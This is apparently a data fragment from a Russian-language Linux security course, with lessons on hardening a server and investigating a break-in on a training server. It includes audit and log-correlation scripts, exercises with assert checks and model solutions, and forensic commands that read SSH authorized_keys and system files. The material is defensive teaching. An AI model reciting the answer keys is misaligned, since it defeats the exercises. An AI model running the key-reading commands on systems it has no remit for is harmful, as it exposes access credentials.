dig:X`<p>Почему порядок важен?</p><ol><li>Включили экран до разрешения SSH — потеряли сервер.</li><li>Запретили пароли до проверки ключа — потеряли сервер.</li><li>Правильно: ключ работает → проверили в новом окне → запретили пароли → снова проверили.</li><li>Одно изменение за раз. Сломалось — понятно что.</li></ol>`,
err:['Менять всё сразу и не знать, что сломалось.','Отключить SELinux, потому что «мешает», вместо настройки.','Настроить копии и ни разу не попробовать восстановить.'],
sum:['Обновить, закрыть, убрать лишнее, записывать.','Одно изменение за раз, с проверкой.','Слои защиты страхуют друг друга.'],
ex:{q:'Мини-аудит: программа проверяет сервер и ставит оценку.',code:X`server = {
    "updates_waiting": 2,
    "ssh": {"PermitRootLogin": "yes", "PasswordAuthentication": "yes"},
    "open_ports": [22, 23, 80, 443, 4444],
    "allowed_ports": [22, 80, 443],
    "firewall": False,
    "remote_logs": False,
    "backup_tested_days_ago": 200,
}
rules = [
    ("Обновления установлены", server["updates_waiting"] == 0, 20),
    ("root не входит по SSH", server["ssh"]["PermitRootLogin"] == "no", 15),
    ("Вход только по ключу", server["ssh"]["PasswordAuthentication"] == "no", 20),
    ("Нет лишних портов", set(server["open_ports"]) <= set(server["allowed_ports"]), 15),
    ("Экран включён", server["firewall"], 10),
    ("Журналы хранятся отдельно", server["remote_logs"], 10),
    ("Копию проверяли за 90 дней", server["backup_tested_days_ago"] <= 90, 10),
]
score = 0
for name, ok, points in sorted(rules, key=lambda r: (r[1], -r[2])):
    score += points if ok else 0
    print("[+]" if ok else "[ ]", f"{points:>3}", name)
print("Оценка:", score, "из", sum(r[2] for r in rules))`},
task:{q:'Напишите <code>ufw(ports, office)</code>: верните список команд в верном порядке. Сначала <code>"ufw default deny incoming"</code>, затем для порта 22 — <code>"ufw allow from СЕТЬ to any port 22"</code>, для остальных портов по возрастанию — <code>"ufw allow ПОРТ"</code>, последней — <code>"ufw enable"</code>. Правило для 22 нужно всегда, даже если его нет в списке.',
start:X`def ufw(ports, office):
    return ["ufw enable"]

print("\n".join(ufw([443, 80, 22], "10.0.0.0/24")))`,
check:X`assert ufw([443, 80, 22], "10.0.0.0/24") == ["ufw default deny incoming", "ufw allow from 10.0.0.0/24 to any port 22", "ufw allow 80", "ufw allow 443", "ufw enable"], "Проверьте порядок: запрет, SSH из офиса, остальные по возрастанию, включение"
assert ufw([], "10.1.0.0/16") == ["ufw default deny incoming", "ufw allow from 10.1.0.0/16 to any port 22", "ufw enable"], "SSH нужен всегда, иначе потеряем сервер"
assert ufw([80, 80], "a")[2:] == ["ufw allow 80", "ufw enable"], "Повторы уберите"`,
sol:X`def ufw(ports, office):
    cmds = ["ufw default deny incoming", f"ufw allow from {office} to any port 22"]
    cmds += [f"ufw allow {p}" for p in sorted(set(ports) - {22})]
    return cmds + ["ufw enable"]

print("\n".join(ufw([443, 80, 22], "10.0.0.0/24")))`},
quiz:[['Что сделать первым на новом сервере?',['Поставить сайт','Обновить систему','Сменить обои'],1,'Старые дыры ищут роботы, и находят за часы.'],['Зачем отправлять журналы на другую машину?',['Там больше места, и они дольше не удаляются','Взломщик не сможет их стереть','Так быстрее'],1,'Записи на взломанном сервере ненадёжны.'],['SELinux мешает программе. Верное решение?',['Отключить','Настроить правило для неё','Удалить программу'],1,'Отключая, вы снимаете целый слой защиты.']],
hw:'Запустите lynis на своём Linux или виртуальной машине и исправьте три совета.',
ref:[['sudo apt install unattended-upgrades','Исправления сами'],['sudo ufw default deny incoming','Запретить входящее'],['sudo fail2ban-client status sshd','Кто заблокирован'],['sudo lynis audit system','Проверка сервера'],['aa-status, getenforce','Работает ли AppArmor или SELinux'],['sudo auditctl -w /etc/passwd -p wa','Следить за изменениями файла'],['sudo aide --check','Не подменили ли системные файлы'],['timedatectl','Время и синхронизация'],['systemd-analyze security nginx','Насколько закрыта служба'],['chage -M 365 anna','Срок пароля'],['mount -o noexec,nosuid','Запретить запуск программ с раздела, например с /tmp'],['sysctl -a | grep rp_filter','Сетевые настройки ядра'],['Ansible, CIS Benchmarks','Настройка кодом и готовые требования']]},

{id:'lx-hunt',t:'Linux: ищем взломщика',demo:['d-shell'],goal:'Расследуете взлом учебного сервера от первого следа до уборки.',
s:'Сыщик не бегает по дому с криками. Он идёт по комнатам в одном и том же порядке и записывает, что увидел. Порядок спасает от паники и забытых углов.',
body:X`<h3>Порядок обхода</h3><ol><li><b>Кто здесь?</b> <code>w</code>, <code>last</code>, <code>lastb</code>. Незнакомые адреса и часы.</li><li><b>Что работает?</b> <code>ps aux --sort=-%cpu</code>, дерево процессов.</li><li><b>С кем говорим?</b> <code>ss -tnp</code>, <code>ss -tlnp</code>.</li><li><b>Что изменилось?</b> <code>find / -mtime -2 -type f</code>, особенно <code>/etc</code>, <code>/tmp</code>, папка сайта.</li><li><b>Как закрепился?</b> cron, службы, ключи, пользователи, <code>.bashrc</code>.</li><li><b>Как вошёл?</b> <code>auth.log</code> и журнал сайта вокруг самого раннего следа.</li></ol>
<h3>Правила</h3><ul><li>Сначала <b>копируем улики</b> на другую машину: журналы, список процессов, соединения, сам файл.</li><li>Программам на взломанном сервере верить нельзя: <code>ps</code> и <code>ls</code> могли подменить.</li><li>История команд <code>~/.bash_history</code> полезна, но её легко стереть. Пустая история — тоже след.</li><li>Время файла подделывают через <code>touch</code>. Сверяйте с журналами.</li></ul>
<h3>Лечить или ставить заново?</h3><p>Если злодей получил root, честный ответ один: <b>ставить заново</b> из чистого образа и вернуть данные из чистой копии. Вы никогда не узнаете, всё ли нашли. А дыру надо закрыть <b>до</b> возвращения в сеть.</p>`,
dig:X`<p>Собираем историю учебного сервера.</p><ol><li>10:01:12 — адрес 203.0.113.9 подбирает пароли.</li><li>10:01:25 — вошёл как oleg. Вот момент взлома.</li><li>10:02:40 — oleg через sudo открыл crontab. У Олега были права администратора!</li><li>Журнал сайта: тот же адрес загрузил <code>shell.php</code>.</li><li>10:20 — cron запустил майнер.</li><li>Корень беды: слабый пароль Олега и вход по паролю. Второе: загрузка принимает программы. Чиним оба места.</li></ol>`,
err:['Сразу удалить всё чужое и остаться без улик.','Найти один запасной вход и успокоиться.','Вернуть сервер в сеть, не закрыв дыру.'],
sum:['Кто, что работает, с кем говорит, что изменилось, как закрепился, как вошёл.','Улики копируем до уборки.','Был root у злодея — ставим заново.'],
ex:{q:'Склеиваем журнал входов и журнал сайта: полная история одного адреса.',code:X`import re

AUTH = """10:01:12 Failed password for root from 203.0.113.9
10:01:19 Failed password for oleg from 203.0.113.9
10:01:25 Accepted password for oleg from 203.0.113.9
10:15:09 Accepted password for anna from 10.0.0.7"""
WEB = """10:00:41 203.0.113.9 GET /admin 404
10:03:05 203.0.113.9 POST /upload 200
10:03:11 203.0.113.9 GET /upload/shell.php 200
10:04:00 10.0.0.7 GET / 200"""

events = []
for line in AUTH.splitlines():
    t, res, user, ip = re.match(r"(\S+) (\w+) password for (\w+) from (\S+)", line).groups()
    events.append((t, ip, f"{'ВОШЁЛ' if res == 'Accepted' else 'не вошёл'} как {user}"))
for line in WEB.splitlines():
    t, ip, method, path, code = line.split()
    events.append((t, ip, f"сайт: {method} {path} -> {code}"))

bad = {ip for t, ip, what in events if what.startswith("не вошёл")}
for ip in bad:
    print("Адрес", ip)
    for t, who, what in sorted(events):
        if who == ip:
            print("  ", t, what)`},
task:{q:'Напишите <code>breach(log)</code>. Строки: <code>время Failed|Accepted имя адрес</code>. Верните первую по порядку удачу, перед которой с того же адреса было не меньше трёх неудач, — кортеж <code>(время, имя, адрес)</code>. Если такой нет — <code>None</code>.',
start:X`def breach(log):
    return None

print(breach("1 Failed a x\n2 Failed b x\n3 Failed c x\n4 Accepted c x"))`,
check:X`assert breach("1 Failed a x\n2 Failed b x\n3 Failed c x\n4 Accepted c x") == ("4", "c", "x"), "Неудачи считаем по адресу, имена могут быть разными"
assert breach("1 Failed a x\n2 Accepted a x") is None, "Одна опечатка — не взлом"
assert breach("1 Failed a x\n2 Failed a y\n3 Failed a x\n4 Accepted a x") is None, "Неудачи с разных адресов не складывайте"
assert breach("1 Failed a x\n2 Failed a x\n3 Failed a x\n4 Accepted b y\n5 Accepted a x") == ("5", "a", "x"), "Вход с чужого адреса y ни при чём"`,
sol:X`def breach(log):
    fails = {}
    for line in log.splitlines():
        t, res, user, ip = line.split()
        if res == "Failed":
            fails[ip] = fails.get(ip, 0) + 1
        elif fails.get(ip, 0) >= 3:
            return (t, user, ip)
    return None

print(breach("1 Failed a x\n2 Failed b x\n3 Failed c x\n4 Accepted c x"))`},
quiz:[['Что сделать до удаления вируса?',['Перезагрузить','Скопировать улики','Поставить антивирус'],1,'После удаления доказательств не будет.'],['У злодея были права root. Как лечить?',['Сменить пароль root и проверить сервер антивирусом','Поставить систему заново из чистого образа','Удалить один файл'],1,'Всё найти невозможно.'],['История команд пуста. О чём это говорит?',['Никто не входил','Возможно, её стёрли','Мало места'],1,'Отсутствие следа — тоже след.']],
hw:'Напишите на одной странице свой порядок обхода сервера с командами. Это ваш первый плейбук.',
ref:[['last -a, lastb','Удачные и неудачные входы'],['lastlog','Последний вход каждого'],['find / -newer /etc/hostname -type f 2>/dev/null','Файлы новее выбранного'],["find /srv -name '*.php' -mtime -7",'Новые программы на сайте'],['ls -la --time-style=full-iso','Точное время файлов'],['stat файл','Все три времени файла'],['cat /home/*/.ssh/authorized_keys','Все ключи входа'],['cat /etc/ld.so.preload','Почти всегда должен отсутствовать'],['journalctl --since "2026-12-20 10:00"','Журнал с нужного часа'],['ausearch -f /etc/passwd','Кто трогал файл, если работает auditd'],['debsums -c','Какие файлы пакетов изменены'],['tar -czf улики.tgz /var/log','Собрать журналы'],['chkrootkit, rkhunter','Поиск известных руткитов'],['UAC, Velociraptor','Сбор улик со многих машин']]}
)}
